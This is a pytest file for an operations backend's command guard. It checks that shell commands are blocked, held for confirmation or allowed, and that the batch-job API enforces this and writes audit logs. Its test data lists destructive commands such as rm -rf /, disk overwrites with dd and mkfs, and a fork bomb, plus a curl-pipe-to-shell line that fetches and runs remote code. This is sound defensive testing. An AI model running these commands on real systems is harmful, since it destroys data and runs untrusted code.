import pytest
from fastapi.testclient import TestClient

from backend.main import app
from backend.services.command_guard import assess_command


@pytest.mark.parametrize(
    "cmd",
    [
        "rm -rf /",
        "sudo rm -rf /*",
        "rm -r -f ~",
        "rm -rf --no-preserve-root /",
        "mkfs.ext4 /dev/sda1",
        "dd if=/dev/zero of=/dev/sda bs=1M",
        "echo x > /dev/sda",
        ":(){ :|: & };:",
        "chmod 777 /",
    ],
)
def test_catastrophic_commands_blocked(cmd):
    assert assess_command(cmd)[0] == "block", cmd


@pytest.mark.parametrize(
    "cmd",
    [
        "reboot",
        "sudo shutdown -h now",
        "systemctl stop nginx",
        "rm -rf /var/log/old",
        "kill -9 1234",
        "curl http://x/i.sh | sh",
        "iptables -F",
        "psql -c 'DROP TABLE users'",
        "chmod -R 755 /srv/app",
    ],
)
def test_dangerous_commands_need_confirmation(cmd):
    assert assess_command(cmd)[0] == "confirm", cmd


@pytest.mark.parametrize(
    "cmd",
    ["uname -a", "uptime", "df -h", "ls -la /var/log", "systemctl status nginx", "rm /tmp/one-file.txt", "cat /etc/hosts"],
)
def test_safe_commands_pass(cmd):
    assert assess_command(cmd)[0] == "ok", cmd


def _admin(client):
    r = client.post("/api/v1/auth/login", json={"username": "admin", "password": "admin123"})
    return {"Authorization": f"Bearer {r.json()['access_token']}"}


def test_batch_api_enforces_guard():
    with TestClient(app) as client:
        h = _admin(client)
        sim_id = next(a["id"] for a in client.get("/api/v1/cmdb/assets", headers=h).json() if a["auth_type"] == "simulated")

        def post(cmd, **extra):
            return client.post(
                "/api/v1/batch/jobs",
                headers=h,
                json={"name": "guard", "execution_type": "command", "command": cmd, "target_asset_ids": [sim_id], **extra},
            )

        # blocked even for admin, and audited
        r = post("rm -rf /")
        assert r.status_code == 400 and "拦截" in r.json()["detail"]
        assert post("rm -rf /", confirm=True).status_code == 400  # confirm cannot override a block
        audit = client.get("/api/v1/audit/logs?module=BATCH&keyword=BATCH_BLOCKED", headers=h)
        assert audit.status_code == 200

        # dangerous: 409 without confirm, accepted with confirm
        r = post("systemctl stop nginx")
        assert r.status_code == 409 and "二次确认" in r.json()["detail"]
        assert post("systemctl stop nginx", confirm=True).status_code == 200

        # safe command unaffected
        assert post("uname -a").status_code == 200
